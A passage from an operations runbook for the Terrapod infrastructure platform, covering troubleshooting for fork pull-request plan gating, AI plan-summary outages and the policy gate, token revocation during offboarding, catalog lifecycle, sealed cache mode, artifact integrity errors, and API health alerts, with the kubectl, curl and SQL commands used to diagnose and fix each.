2. **Confirm the VCS provider isn't itself degraded.** Check the provider's status page (`status.github.com` / `status.gitlab.com`). If there's an ongoing incident, the retries are doing their job; the error is expected and self-clears.
3. **Look for repeated entries for the same `(workspace_id, sha)`** — sustained failures across multiple runs point at auth, not transient. Single-run misses on different workspaces during the same window point at a VCS-side incident.

### Resolution

- **Token / scope issue**: rotate the token on the VCS connection (`/admin/vcs-connections`). For GitHub Apps, re-install the App with the necessary `Commit statuses: Write` permission.
- **VCS-side incident**: nothing to do; status will not auto-recover for already-failed posts (no re-enqueue). The next run on the same SHA, or any branch update, posts a fresh status.
- **Forcing a fresh post**: queue a no-op plan-only run on the same commit. This produces a new sequence of state transitions, each of which re-enqueues a commit-status update.

### Verification

- Run logs after the rotation show `level=info logger=terrapod.services.gitlab_service msg="GitLab commit status posted"` (or the equivalent for GitHub).
- The PR check on the next pushed commit lands within ~30 seconds of the run completing.

---

## A pull request from a fork gets no plan

**Symptom**: a contributor opens a pull request from their own fork, every
other pull request on the repository plans normally, and this one produces no
run at all — no errored run, no commit status, nothing in the workspace's run
list.

**Why**: this is the default, not a fault. A speculative plan runs the pull
request author's code with the workspace's full credential set, and a fork
author has neither write access to the base repository nor the ability to
merge — so the plan would be the only path by which their code reaches those
credentials. `allow-fork-pr-plans` is `false` by default, so assume a fork pull request does not plan unless someone turned it on
([GHSA-gp5w-76rw-c452](https://github.com/mattrobinsonsre/terrapod/security/advisories/GHSA-gp5w-76rw-c452)).

A pull request from a branch **in the repository itself** is never affected by
this. If one of those stopped planning, the cause is elsewhere — start at
[Speculative plans not appearing for
PRs/MRs](vcs-integration.md#speculative-plans-not-appearing-for-prsmrs).

### Diagnosis

The poller logs each skip, with the workspace and the pull request:

```sh
kubectl logs deploy/terrapod-api --tail=2000 | grep fork_plan_skipped
```

`vcs.pr.fork_plan_skipped` is the workspace case;
`module_impact.fork_pr_skipped` and
`module_impact.fork_pr_skipped_for_workspace` are the module-impact ones.

Then read the setting:

```sh
curl -s -H "Authorization: Bearer $TOKEN" \
  "$TERRAPOD_URL/api/v2/workspaces/$WS_ID" \
| jq '.data.attributes."allow-fork-pr-plans"'
```

One more thing to rule out before concluding it is a fork: Terrapod fails
**closed**, so a pull request whose head repository has been deleted is
treated as a fork even though it was raised from a branch. The log line names
the pull request, so compare it with what the provider shows.

### Resolution

Decide whether this workspace should accept code from outside the
repository's write boundary. If it should — a public module repository taking
community contributions, with a workspace holding nothing worth taking:

```sh
curl -X PATCH "$TERRAPOD_URL/api/v2/workspaces/$WS_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/vnd.api+json' \
  -d '{"data":{"type":"workspaces","attributes":{"allow-fork-pr-plans":true}}}'
```

The next poll cycle picks the pull request up; no push to the branch is
needed, because the gate is re-evaluated each cycle and nothing was recorded
for the skipped commit.

If it should not, say so on the pull request rather than leaving it silent —
the contributor sees no status at all, which looks like the integration being
broken. A maintainer can reproduce the plan by pushing the branch into the
repository itself, which puts the code back inside the write boundary and
makes the review a deliberate act.

For a workspace created by autodiscovery, set it on the **rule** as well, or
the next workspace the rule creates starts from the default again.

---

## AI plan-summary daily token budget exhausted

**Symptom**: AI plan summary panels on run detail pages start showing "Summary skipped for this run" (italic grey muted text) instead of the LLM description. New `plan_summaries` rows arrive with `status='skipped'` and `error_message='daily token budget exhausted'`. With the policy gate off, the run lifecycle itself is unaffected (plan / apply / lock state machine continues normally) and only the summary surface is muted. **Unless the policy gate is on** (`ai_summary.policy.enabled`): under `enforcement_level: mandatory` a budget exhaustion or a model fault records an `errored` verdict, and an errored verdict HOLDS the run — the gate fails closed, so an AI outage does stop applies. Check `blocked-by: ai-policy` on held runs before concluding the AI subsystem cannot be the cause.

**Why**: `api.config.ai_summary.daily_token_budget` caps the total *output* tokens spent across all summaries per UTC day. A Redis counter at `tp:ai_summary:budget:YYYYMMDD` (key TTL ~36h) accumulates `usage.completion_tokens` from every successful summariser call. When the next call would push past the cap, the handler short-circuits before invoking LiteLLM, writes a `status='skipped'` row, and emits the `plan_summary_ready` SSE event. The counter rolls over at the next UTC midnight automatically — no operator action is required for normal recovery.

### Diagnosis

1. **Confirm the budget actually exhausted** rather than a provider outage:
   ```bash
   kubectl exec -n <ns> <redis-pod> -- redis-cli GET "tp:ai_summary:budget:$(date -u +%Y%m%d)"
   # Compare against the configured cap:
   kubectl get configmap <release>-api-config -n <ns> -o jsonpath='{.data.config\.yaml}' \
     | grep -A1 ai_summary | grep daily_token_budget
   ```
   If the Redis value is at or above the cap, the budget is the cause. If well below, look at `plan_summaries.error_message` for the actual reason.

2. **Quantify the runaway** — query the last 24h of summaries:
   ```sql
   SELECT kind, status, count(*), sum(output_tokens) AS out_tokens
   FROM plan_summaries
   WHERE created_at > now() - interval '24 hours'
   GROUP BY kind, status ORDER BY out_tokens DESC;
   ```
   Look for a workspace or kind disproportionately consuming tokens (e.g. a flapping VCS workspace re-summarising the same plan many times).

### Resolution

- **Wait for UTC midnight reset.** If the spend is in line with normal usage and you just hit the cap because of a busy day, do nothing — the next plan after 00:00 UTC summarises again.
- **Bump the cap and `helm upgrade`** if the cap is too tight for legitimate steady-state use:
  ```yaml
  api:
    config:
      ai_summary:
        daily_token_budget: 10000000  # was 5000000
  ```
- **Set `daily_token_budget: 0`** for unlimited. Do this only if you have a separate cost guardrail upstream (provider-side spend limit, gateway quota, etc.).
- **Force-reset the counter** as an emergency measure (e.g. a runaway workspace already fixed):
  ```bash
  kubectl exec -n <ns> <redis-pod> -- redis-cli DEL "tp:ai_summary:budget:$(date -u +%Y%m%d)"
  ```
  The counter rebuilds from the next successful summary. Reset doesn't replay missed summaries — they stay `status='skipped'` for the historical runs.

### Verification

- Redis `tp:ai_summary:budget:<date>` is below the configured cap.
- New plans land with `plan_summaries.status='ready'` rather than `skipped`.
- The run-detail UI panel re-renders with markdown content within ~30 seconds of the plan reaching `planned`.

> **The AI cost estimate shares this same daily budget counter and provider path**, as does the plan summary's [grounded design review](ai-plan-summary.md#grounded-design-review) (extra `risk_factors` on the same `plan_summaries` row). They ride the same `ai_summary.enabled` switch, so a budget exhaustion or a provider outage mutes these surfaces the same way (`cost_summaries` rows land `status='skipped'` / `'errored'`, and the plan summary loses its design-review factors), and the same reset / re-enable steps recover them. A muted AI surface is purely cosmetic **only while the policy gate is off**. **Unless the policy gate is on** (`ai_summary.policy.enabled`): under `enforcement_level: mandatory` a budget exhaustion or a model fault records an `errored` verdict, and an errored verdict HOLDS the run — the gate fails closed, so an AI outage does stop applies. Check `blocked-by: ai-policy` on held runs before concluding the AI subsystem cannot be the cause.

---

## AI plan-summary provider outage / credential failure

**Symptom**: AI summary panels show "Summariser failed" with an upstream error (HTTP 401 / 403 / 5xx, timeout, or model-not-found). The `plan_summaries` table accumulates rows with `status='errored'` and `error_message` carrying the LiteLLM exception. The run lifecycle is unaffected **while the policy gate is off**. **Unless the policy gate is on** (`ai_summary.policy.enabled`): under `enforcement_level: mandatory` a budget exhaustion or a model fault records an `errored` verdict, and an errored verdict HOLDS the run — the gate fails closed, so an AI outage does stop applies. Check `blocked-by: ai-policy` on held runs before concluding the AI subsystem cannot be the cause.

**Why**: the summariser's failure path is best-effort by design — every exception from `litellm.acompletion()` is caught, logged, and recorded as an `errored` row. The trigger handler never raises into the scheduler.

**With the policy gate OFF** (the default) that is the whole story: a sustained provider outage does not block plans, applies, VCS comments, or any other run state, and only the summary surface goes red.

**With the gate ON and `enforcement_level: mandatory` it is not.** The same `errored` row the summariser writes as a best-effort failure is a BLOCKING verdict to the gate — a verdict that could not be reached is not consent, so it fails closed and holds the run. A run held with no verdict at all is held too. During a provider outage that means applies stop fleet-wide, and the exit is a per-run override (`POST /runs/{id}/actions/override-ai-policy`) or setting `enforcement_level: advisory` until the provider recovers. Do not read the best-effort description above as covering this case.

### Diagnosis

1. **Inspect the most recent failure messages** to identify the upstream issue:
   ```sql
   SELECT kind, error_message, count(*)
   FROM plan_summaries
   WHERE status = 'errored' AND created_at > now() - interval '1 hour'
   GROUP BY kind, error_message ORDER BY count DESC;
   ```
   The error text comes straight from LiteLLM — Bedrock IAM, OpenAI 429, Anthropic 401, etc. each present distinctively.

2. **Confirm the provider isn't degraded** (Bedrock service health dashboard, OpenAI status, Anthropic status). Provider-side incidents auto-clear once upstream stabilises; no operator action is needed.

3. **For Bedrock IAM failures** specifically — verify the API pod's IRSA identity is still admitted by the cross-account trust policy on the `ai_summary.auth.aws_role_arn`:
   ```bash
   kubectl exec -n <ns> <api-pod> -- aws sts get-caller-identity
   kubectl exec -n <ns> <api-pod> -- aws sts assume-role \
     --role-arn "$(grep aws_role_arn /etc/terrapod/config.yaml | awk '{print $2}' | tr -d '"')" \
     --role-session-name diag
   ```

### Resolution

- **Provider outage**: no action; summaries auto-recover when upstream stabilises. The run-detail UI shows the latest errored row's message so reviewers see what's failing.
- **Credential / scope issue** (API key revoked, IRSA trust policy edited, cross-account role deleted): fix at the source. If using the bearer path, rotate the secret value:
  ```bash
  kubectl edit secret terrapod-ai-summary-credentials -n <ns>
  # update TERRAPOD_AI_SUMMARY__AUTH__API_KEY, save
  kubectl rollout restart deployment/<release>-api -n <ns>
  ```
- **Emergency disable** if the provider is down for an extended period and the red panels are visible to many reviewers.

  **Turn the GATE off first, and check whether you need to at all.** If
  `ai_summary.policy.enforcement_level` is `mandatory`, disabling summaries
  alone would hold every apply-capable run in the deployment: the gate's
  verdict is produced by the summariser, so none would ever land, and a
  mandatory gate holds a run it has no ruling for. Terrapod now **refuses to
  start** on that combination rather than deadlocking quietly. The validator runs
  when config is loaded, which is at import, so the pod exits before it serves
  anything: you get `CrashLoopBackOff` and the reason in the container log, not
  a failing readiness probe. The fix is the same either way — it is the gate
  that has to move.

  ```yaml
  api:
    config:
      ai_summary:
        # Drop the gate out of the way BEFORE disabling summaries. Either is
        # enough; `advisory` keeps recording verdicts for when the provider
        # returns, `enabled: false` stops the gate entirely.
        policy:
          enforcement_level: advisory   # or: enabled: false
        enabled: false
  ```

  With the gate `advisory` or off, disabling summaries is purely cosmetic and
  the run lifecycle is unaffected, as it always was.
  followed by `helm upgrade ...`. The API pod re-reads its config on rollout and the trigger handler stops registering. All subsequent plans go through without ever attempting to summarise — no `plan_summaries` row is written at all (the handler short-circuits before the DB write). Re-enable when the upstream is healthy.

### Verification

- Errored rows stop accumulating: `SELECT count(*) FROM plan_summaries WHERE status='errored' AND created_at > now() - interval '15 minutes';` returns 0.
- The run-detail UI panel renders summaries with `status='ready'` (after re-enable + a new plan).
- If you emergency-disabled, no `plan_summaries` row appears for new runs and the UI panel doesn't render at all.

---

## Offboarding a User — Revoking Their Tokens

When a person leaves or must be cut off from Terrapod, their **personal (`interactive`) and `service_bound`** API tokens must stop working. There are two layers — an automatic one and an immediate one.

### Symptoms / Trigger

- A user account is disabled at the IdP, or HR/security requests immediate revocation.
- You need to confirm that an ex-user's CI/automation tokens can no longer authenticate.

### Diagnosis

1. **List the user's bound tokens** (admin):
   ```bash
   curl -s -H "Authorization: Bearer $ADMIN_TOKEN" \
     "https://<terrapod>/api/v1/admin/authentication-tokens" \
   | jq '.data[] | select(.attributes."bound-to"=="<email>") | {id, kind, "expires-at": .attributes."expires-at"}'
   ```
2. **Check their last login** — bound tokens are auto-rejected after the idle window:
   ```bash
   # The Redis marker that arms the idle guard (TTL = auth.bound_token_idle_days)
   redis-cli --scan --pattern 'tp:user_seen:<email>'
   ```
   If the key is **absent**, the user is already past the idle window and all their bound tokens are already being rejected.

### Resolution

**Automatic (no action needed):** a `service_bound`/`interactive` token is rejected once its owner hasn't logged in for `auth.bound_token_idle_days` (default 7). Disabling the user at the IdP — so they can no longer complete SSO — is sufficient for the token to lapse within that window. This is the "they can't use a token weeks after offboarding" guarantee, and it requires no operator cleanup.

**Immediate (urgent cut-off):** when you can't wait out the idle window, revoke every token bound to the identity in one call:

```bash
curl -X POST -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  "https://<terrapod>/api/v1/admin/authentication-tokens/actions/revoke-all" \
  -d '{"email": "<email>"}'
# -> {"data": {"email": "<email>", "revoked": N}}
```

This deletes all bound tokens immediately and busts the user's cached role resolution. **Detached (`service_detached`) tokens are unbound and are intentionally NOT affected** — they belong to automation, not the person. If the leaver was the only human who knew a detached token's secret, **rotate** that token instead:

```bash
curl -X POST -H "Authorization: Bearer $ADMIN_TOKEN" \
  "https://<terrapod>/api/v1/authentication-tokens/<token-id>/actions/rotate"
```

**Finding which detached tokens were theirs.** `<token-id>` above presumes you
already know which ones the leaver minted. Every token records who created it,
and the admin listing returns it:

```bash
curl -s -H "Authorization: Bearer $ADMIN_TOKEN" \
  "https://<terrapod>/api/v1/admin/authentication-tokens?kind=service_detached" \
| jq -r '.data[]
         | select(.attributes["created-by"] == "leaver@example.com")
         | [.id, .attributes.description] | @tsv'
```

`created_by` on the row is the durable record, not the audit log: a detached
token may live up to `auth.service_token_max_ttl_hours` (default a year) while
`audit.retention_days` defaults to 90, so the creation event is purged well
before the token expires. The numbers, and why there is no SCIM, are in
[deprovisioning and offboarding](security-hardening.md#deprovisioning-and-offboarding-why-there-is-no-scim).

### Verification

- `revoke-all` returned a `revoked` count matching the diagnosis list.
- Re-running the diagnosis list query returns no tokens for the email.
- An attempt to use one of the revoked tokens returns `401`.
- For the idle path: with the `tp:user_seen:<email>` key absent, a previously-working bound token now returns `401`.

---

## Service Catalog — instance lifecycle incidents

The catalog provisions **and** destroys real infrastructure on behalf of self-service users, so its failure modes touch live infra. A catalog instance is an ordinary agent-mode workspace stamped with `catalog_item_id`; manage it through the catalog surface (`/api/v1/catalog-instances/...`), not the raw workspace API (which 409s on catalog workspaces).

### Destroy failed and exhausted its retries (instance stuck `errored`)

**Symptom**: a catalog destroy ran, failed, was auto-retried (`runners.lifecycleDestroyRetries`, default 2), and the instance is still present with its latest run `errored`. The workspace was **not** archived (archive only happens on a *successful* destroy), so no data was lost — the infra may be fully or partially still up.

1. **Find the failing run + reason.** Open the instance's **workspace page** (`/workspaces/{id}`) — run status, plan/apply output, and the AI failure analysis live there. Catalog/UI surfaces show no per-instance run detail; the workspace is where you diagnose.
   ```bash
   kubectl logs deploy/terrapod-api --tail=3000 | grep -E "Lifecycle destroy retry|catalog-lifecycle"
   ```
   `Lifecycle destroy retry queued attempt=N/M` shows the attempts; `skipped: no uploaded configuration version` means the config version is gone (see below).
2. **Decide if it's transient.** Most destroy failures are ordering/eventual-consistency (an ENI still attached, a bucket not empty, an LB draining). If so, re-trigger the destroy once the dependency clears: `POST /api/v1/catalog-instances/{id}/destroy` with `auto-apply: true` (catalog `use`). On success the workspace archives.
3. **If it's a real blocker** (a `prevent_destroy` lifecycle, a protected resource, a permission gap), fix the underlying cause, then re-destroy. The retry budget resets each "episode" (consecutive errored lifecycle destroys), so a fresh destroy after a successful intervening run starts clean.
4. **No config version** (`get_latest_uploaded_cv` is None): the retry intentionally skips (a config-less destroy can't target anything). Re-publish/reconfigure the instance (`PATCH .../catalog-instances/{id}`) to regenerate a config version, then destroy.

**Verification**: `GET /catalog-instances/{id}` 404s or the workspace `lifecycle-state` is `archived`; no further `Lifecycle destroy retry queued` log lines for that workspace.

### Orphaned instance (infra abandoned, untracked)

**Symptom**: someone used the discouraged **Orphan** escape hatch (`DELETE /catalog-instances/{id}?orphan=true`, or the admin-only UI action) — the catalog record is gone but the cloud resources are still running, now unmanaged.

1. **Confirm via audit.** The orphan is audit-logged (`Catalog instance orphaned: workspace deleted, infrastructure abandoned`, with workspace name + actor) and captured by the audit middleware (`/api/v1/admin/audit-log?filter[action]=DELETE`).
2. **Reclaim the infra.** There is no Terrapod state for it anymore — adopt it back under IaC: re-provision the same catalog item (or a plain workspace) and `terraform import` the live resources, or tear it down directly in the cloud console. Prefer `destroy` over `orphan` next time so this doesn't recur.

### Stuck provision (run never progresses)

**Symptom**: a provision returned `201` (instance + workspace created) but the first run sits in `pending`/`queued`/`planning` and never applies.

1. This is an ordinary agent-run stall — follow **[Stale Run](#stale-run-errored-after-timeout)** and **[Listener Offline](#listener-offline)**: check the instance's workspace page for the run, confirm the agent pool (the item's `allowed-agent-pool-ids`) has an online listener, and check `kubectl get jobs -n terrapod-runners`.
2. **Non-auto-apply provisions wait for confirmation.** If the run is `planned` and waiting, confirm it from the catalog surface (`POST /catalog-instances/{id}/confirm`, catalog `use`) — the workspace clamp means the provisioner can't confirm via the workspace run API.
3. A common first-provision failure is the **module isn't resolvable** (no uploaded version, or a private registry the runner can't reach) — the workspace's run log shows the `init` error.

### Recover an archived catalog workspace

**Symptom**: an instance was destroyed (archived) and you need its history or state back (e.g. a destroy you regret, or to audit what was provisioned).

- **Archive is a soft delete** — the workspace row, its state versions, and run history are **retained** (`lifecycle_state = "archived"`), only hidden from the active catalog/workspace lists. State and audit are recoverable.
- To restore visibility, flip `lifecycle_state` back to `active` on the workspace row (DBA action — there is intentionally no API to "un-destroy", since the infra was torn down). The workspace's last state version is still in object storage under its state key.
- If you need the **infrastructure** back (not just the record), re-provision the catalog item with the same inputs — the wrapper is regenerated deterministically from the item + inputs.

---

## Sealed (cache-only) mode — runs failing with cache-miss 404

**Symptom**: after enabling `registry.cache_only: true` (air-gap / sealed mode), runner Jobs fail early — `terraform`/`tofu` `init` can't fetch its CLI binary or a provider, and the API logs / run errors show a **404** with a message like *"… is not in the cache and sealed (cache_only) mode is enabled. Pre-populate it … before sealing, or disable registry.cache_only."* Every run that needs an un-cached artifact fails; runs whose binary + providers are all cached keep working.

This is **by design** — sealed mode guarantees no upstream fetch ever happens, so a cache miss is an actionable error rather than a silent (and, with no egress, doomed) upstream attempt. It is not data loss; nothing is destroyed.

### Diagnosis

- Confirm sealed mode is on: `registry.cache_only` in the API ConfigMap (`helm get values` / the rendered `config.yaml`).
- Identify the missing artifact from the 404 detail (tool+version+os/arch, or provider `host/ns/type@version`).
- List what IS cached: `GET /api/v1/admin/binary-cache` and `GET /api/v1/admin/provider-cache` (admin), or the `/admin/binary-cache` UI.
- **A sealed node fails on a missing COLLECTION or IMAGE as readily as on a missing provider**, and those are different routes. For the language-package cache: `GET /api/v1/admin/package-cache` for what is held, and `GET /api/v1/admin/package-cache/sources` for what could be warmed at all — its `meta.sealed` is there to answer "can I warm right now" before you try. For container images: the OCI cache's own listing. A configure installing its collections is the slowest first run there is, so it is the one most worth warming and the one most likely to be the symptom here.
- Remember partial versions resolve **only against the cache** when sealed — a workspace pinned to `engine_version = "1.12"` needs a cached `1.12.x`; if none is cached the resolve itself 404s.
- The **platform Terrapod provider** (`<host>/default/terrapod`) and the **SHA256SUMS** used for runner re-verification are subject to the same gate — they must be cached too (SHA256SUMS are persisted when the binary is warmed under `verify=signature`).

### Resolution

1. **Preferred — warm the missing artifacts, keep sealed.** Sealed mode refuses to fetch, so warm from a path that *can* reach the source:
   - Temporarily set `registry.cache_only: false` (optionally with the upstream overrides pointing at an internal mirror), bulk-warm the needed entries via `POST /api/v1/admin/binary-cache/warm-bulk` or the **Warm cache** UI panel, confirm they appear in the cache lists, then set `cache_only: true` again. See [Cache pre-population](registry.md#cache-pre-population).
   - Or warm a staging Terrapod that shares/replicates the same object store + DB, so the sealed instance sees the artifacts.
   - The package and image caches have their own warm routes — `POST /api/v1/admin/package-cache/warm` and `POST /api/v1/admin/oci/warm`, plus the **Warm package and image caches** panel on the same `/admin/binary-cache` page. While still sealed they answer `409` with `Warm before sealing, or unseal to warm.`, which is the same gate as above rather than a separate fault.
2. **Escape hatch — unseal.** Set `registry.cache_only: false` to re-allow upstream fall-through (only viable if the instance actually has egress to upstream or an internal mirror).

### Verification

- Re-list the binary/provider caches and confirm the previously-missing artifact (and the right partial-version match) is present.
- Re-queue the failed run; `init` now resolves the binary + providers from cache and the run proceeds.
- Note: the artifact-retention sweeper intentionally **skips** all three pull-through caches while sealed — binary, provider **and** package (PyPI, npm, Galaxy, Go, NuGet, Pulumi plugins) — so warmed artifacts won't be evicted out from under a sealed instance. See [Cache Entries](artifact-retention.md#cache-entries-provider-binary--package).

---

## An uploaded artifact stops serving — 503 "not those bytes" / "uploaded again"

**Symptom**: an install that was working fails with a **503** from a package proxy naming one artifact, an uploader and either *"Refusing to serve it: an uploaded artifact's recorded digest is the whole of its integrity story, and these are not those bytes"* or *"its object is missing from storage … it has to be uploaded again"*. Other packages keep serving.

This is the [operator-upload](package-cache.md#uploading-a-vetted-artifact) posture refusing rather than guessing. The stored object no longer agrees with the record for an artifact somebody vetted, and the record is the only thing that can say what it should be — there is no upstream for an upload.

**It is a 503 and not a 404 deliberately**, and it is not a cache miss. Reporting a miss would have one of two wrong outcomes: unsealed, the miss is filled from upstream, silently replacing vetted content with unvetted under the coordinates the operator curated; sealed, the miss deletes the row, discarding the only record of what should be there.

### Diagnosis

1. **Read the artifact out of the message** — it names the ecosystem, the package, the filename and `uploaded_by`, which is the person to ask what was approved.
2. **Confirm it against the record**: `GET /api/v1/admin/package-cache?ecosystem=<eco>&name=<name>`. An uploaded artifact reads `attestation: operator-upload` with `uploaded-by`, `upload-reference` and the `digest` computed when it arrived.
3. **Get the verdict**: `POST /api/v1/admin/package-cache/{id}/verify` re-reads the object and re-hashes it. `ok: false` with `stored-size` differing says the bytes are not the approved ones; `ok: false` with the object missing says the blob is gone. `ok: null` means the row never carried a digest, so it is not an upload and this runbook is the wrong one.
4. **Ask whether the blob store is the one you think it is.** The commonest cause is a **failover onto a node whose object storage was not replicated**: the ledger replicates completely, so the follower knows exactly what should be there and holds none of it. Check the storage backend's configuration and whether this cache's objects are in the replicated set.
5. A deliberate `replace` in flight produces the same refusal for a moment, between the row being rewritten and the object landing. `replaced-at` on the row says whether one just happened.

### Resolution

1. **Re-upload the artifact** — the same coordinates, the same bytes. An upload of the identical artifact is not a replacement, is not refused, and re-writes the object, which is the one repair available for something with no upstream:
   ```sh
   curl -X POST -H "$AUTH" \
     https://terrapod.example.com/api/v1/admin/package-cache/pypi/artifacts \
     -F project=<project> -F filename=<filename> -F file=@<the approved file>
   ```
   Verify again afterwards and expect `ok: true`.
2. **If the bytes you have are NOT the approved ones**, do not upload them to clear the error. `replaced-digest` and your own `upload-reference` are what identify what was approved; go back to that before serving anything.
3. **Fix the cause, not the artifact.** If this followed a failover, storage-layer replication of this cache is the fix — an uploaded artifact cannot be re-fetched from anywhere, so for a sealed deployment replicating it is a requirement rather than a choice, and without it recovery is re-uploading the whole curated set.

### Verification

- `POST .../verify` returns `ok: true` with `computed-digest` equal to `recorded-digest`.
- The failing install resolves; the proxy answers a redirect rather than a 503.
- `GET /api/v1/admin/package-cache` still shows `attestation: operator-upload` and the original `uploaded-by`, which a re-upload of identical bytes leaves alone.

---

## API Down / Not Ready

Fires from the bundled `TerrapodAPIDown` alert: no `terrapod-api` scrape target has been healthy for 2 minutes. The platform is unavailable to the UI, CLI, runners, and listeners.

### Symptoms

- `max(up{job=~".*terrapod-api.*"}) == 0`
- The UI returns 502/503 through the ingress; `terraform`/`tofu` against the cloud backend hang or error.
- `/ready` failing on the API pods.

### Diagnosis

1. **Pod state:**
   ```bash
   kubectl get pods -n <ns> -l app.kubernetes.io/component=api
   kubectl describe pod <api-pod> -n <ns>
   ```
   Look for `CrashLoopBackOff`, `OOMKilled`, failing readiness probes, or `Pending` (unschedulable).
2. **Readiness detail** — `/ready` checks DB + Redis + storage + **migrations** and reports each in a `checks` map. Hit it from inside the cluster:
   ```bash
   kubectl exec -n <ns> deploy/terrapod-api -- python -c "import urllib.request;print(urllib.request.urlopen('http://localhost:8000/ready').read())" 2>&1 || true
   ```
   Read the `checks` map: a `database`/`redis` down almost always means a dependency is down — see [DB Pool Exhaustion](#db-pool-exhaustion) / [Redis Connection Loss](#redis-connection-loss). A `"migrations": "skew: ..."` means **app ↔ schema skew** (#544) — this pod cannot safely serve against the schema it found, so it deliberately reports NOT READY (and is pulled from the LB) instead of 500-ing every request. Startup also logs a loud `SCHEMA SKEW` warning.

   **Read the detail, because skew has two directions and only one of them is a missed migration (#2500):**

   | detail says | what it means | ready? |
   |---|---|---|
   | `BEHIND this code's head …` | the migration for this version did not apply. This pod's code expects a column the database has not got. | no — correct |
   | `ahead of this code's head …` | the schema is newer than this pod's image. **This is normal during a rolling upgrade** and the pod stays ready; you will see it in the log, not in a failing probe. | yes |
   | `a CONTRACTING migration (…) has been applied that this code predates` | a newer release removed a column this pod's image still reads. The pod is correctly out of service and **cannot** be made ready — it has to be replaced. | no — correct |

   A pod reporting the middle row is not a fault to chase. Before #2500 it reported as *behind*, which sent operators looking for a migration that had in fact succeeded.
3. **Recent rollout:**
   ```bash
   kubectl rollout history deploy/terrapod-api -n <ns>
   ```
   A bad image/config (e.g. a migration that didn't run) often correlates with the outage start.
4. **Migrations** — if the detail says `BEHIND`, the migration Job for the current version did not apply (failed pre-upgrade hook that let the rollout proceed, a bare `kubectl set image`, or ArgoCD sync ordering). The detail names the DB revision and this code's head.

### Resolution

- **Dependency down** → restore Postgres/Redis (their runbooks above); the API recovers on the next readiness probe.
- **Schema BEHIND** → run the Alembic migration Job (`helm upgrade` re-runs the pre-upgrade hook, or trigger the migration Job directly). Once the DB reaches the code head, the pods flip to ready on the next probe with no restart needed.
- **A contraction this pod predates** → there is nothing to fix on the database side, and re-running migrations will not help: a column this image reads has been removed by a newer release. Finish the rollout so the pod is replaced by one that expects the new schema. If you need to go back, roll the *database* back first (every migration has a real `downgrade()`), then the image — not the other way round.
- **Bad rollout** → `kubectl rollout undo deploy/terrapod-api -n <ns>`.
- **OOM/crash** → check `kubectl logs --previous`; raise `api.resources` if genuinely under-provisioned (confirm with the OOM `reason` field, don't assume).
- **Unschedulable** → free capacity or fix nodeSelector/taints.

### Verification

- `max(up{job=~".*terrapod-api.*"}) == 1` and `/ready` returns 200.
- The UI loads and a `terraform plan` against the cloud backend succeeds.

---

## High API Error Rate

Fires from `TerrapodHighErrorRate`: more than 5% of API requests returned 5xx over 5 minutes.

### Symptoms

- `sum(rate(terrapod_http_requests_total{status=~"5.."}[5m])) / sum(rate(terrapod_http_requests_total[5m])) > 0.05`
- Intermittent UI/CLI failures rather than a hard outage.

### Diagnosis

1. **Which routes?**
   ```promql
   topk(10, sum by (path_template, status) (rate(terrapod_http_requests_total{status=~"5.."}[5m])))
   ```
2. **Dependency errors** correlate with most 5xx spikes:
   ```promql
   rate(terrapod_db_errors_total[5m]) ; rate(terrapod_redis_errors_total[5m]) ; rate(terrapod_storage_errors_total[5m])
   ```
   Follow the matching runbook ([DB](#db-pool-exhaustion) / [Redis](#redis-connection-loss) / [Storage](#storage-errors)).
3. **Logs** for the offending route:
   ```logql
   {namespace="<ns>", pod=~"terrapod-api.*"} | json | status >= 500
   ```

### Resolution

- Fix the underlying dependency error surfaced above (the common case).
- If 5xx is concentrated on one route after a deploy, roll back (`kubectl rollout undo`) and open a bug.
- If it's load-driven (paired with [High API Latency](#high-api-latency)), scale the API (`api.replicas` / HPA) and check DB pool size.

### Verification

- The 5xx ratio drops back below 5% and stays there.
- `topk` over `{status=~"5.."}` is empty for the previously-failing route.

---

## High API Latency

Fires from `TerrapodHighRequestLatency`: p99 request latency above 5s for 10 minutes.

### Symptoms

- `histogram_quantile(0.99, sum(rate(terrapod_http_request_duration_seconds_bucket[5m])) by (le)) > 5`
- The UI feels slow; SSE reconnects; CLI operations time out.

### Diagnosis

1. **Slow routes:**
   ```promql
   topk(10, histogram_quantile(0.95, sum by (le, path_template) (rate(terrapod_http_request_duration_seconds_bucket[5m]))))
   ```
2. **DB/Redis pressure** — latency usually tracks a saturated dependency. Check connection-pool saturation (see [DB Pool Exhaustion](#db-pool-exhaustion)) and Redis latency.
3. **Event-loop starvation** — a sync call in an async handler stalls the whole worker (see the no-sync-work-in-async invariant). Check for a recent change on the slow route; look for liveness-probe restarts in `kubectl get pods`.
4. **Run load** — a burst of concurrent runs/log-streaming can saturate the API.

### Resolution

- Relieve the saturated dependency (scale Postgres connections / Redis, or the API replicas).
- If a specific route regressed, roll back and fix the blocking call (wrap in `asyncio.to_thread` or make the endpoint `def`).
- Scale API replicas / enable the HPA for sustained load.

### Verification

- p99 latency returns under threshold.
- No API pods are being restarted by the liveness probe.

---

## High Cache Miss Rate

Fires from `TerrapodHighBinaryCacheMissRate` (info): the terraform/tofu binary cache hit rate fell below 50% over the last hour. Not an outage — runs still work by falling back upstream — but slower, and a problem in restricted-network/air-gapped installs.

### Symptoms

- `sum(rate(terrapod_binary_cache_requests_total{result="miss"}[1h])) / sum(rate(terrapod_binary_cache_requests_total[1h])) > 0.5`
- `terraform init` slower than usual; runner egress to `releases.hashicorp.com` / GitHub increasing.

### Diagnosis

1. **Version spread** — many distinct tool versions in use means each is a legitimate first-time miss. Check the workspace `engine_version` distribution.
2. **Eviction too aggressive** — `api.config.artifact_retention.binary_cache_retention_days` (default 30, counted from last access) may be reclaiming entries between uses on a low-traffic instance.
3. **Sealed mode** — if `registry.cache_only` is on, a miss is a hard 404, not a slow fall-through; see [Sealed (cache-only) mode](#sealed-cache-only-mode--runs-failing-with-cache-miss-404) instead.

### Resolution

- **Pre-warm** the versions your fleet pins via `POST /api/v1/admin/binary-cache/warm-bulk` or the **Warm cache** UI panel ([Cache pre-population](registry.md#cache-pre-population)).
- **Raise** `api.config.artifact_retention.binary_cache_retention_days` if eviction is the cause.
- **Consolidate** on fewer tool versions where practical.

### Verification

- The hit ratio recovers above 50% as warmed/again-cached versions are served.
- Per-tool: `sum by (tool) (rate(terrapod_binary_cache_requests_total{result="hit"}[1h]))` rises.

---

## DR restore drill failed

The shipped restore-verify CronJob (`<release>-terrapod-restore-verify`) restores the latest backup into a throwaway sidecar Postgres and asserts core invariants. A failed Job means **the latest backup did not restore cleanly** — treat it as urgent: your backups may not be recoverable.

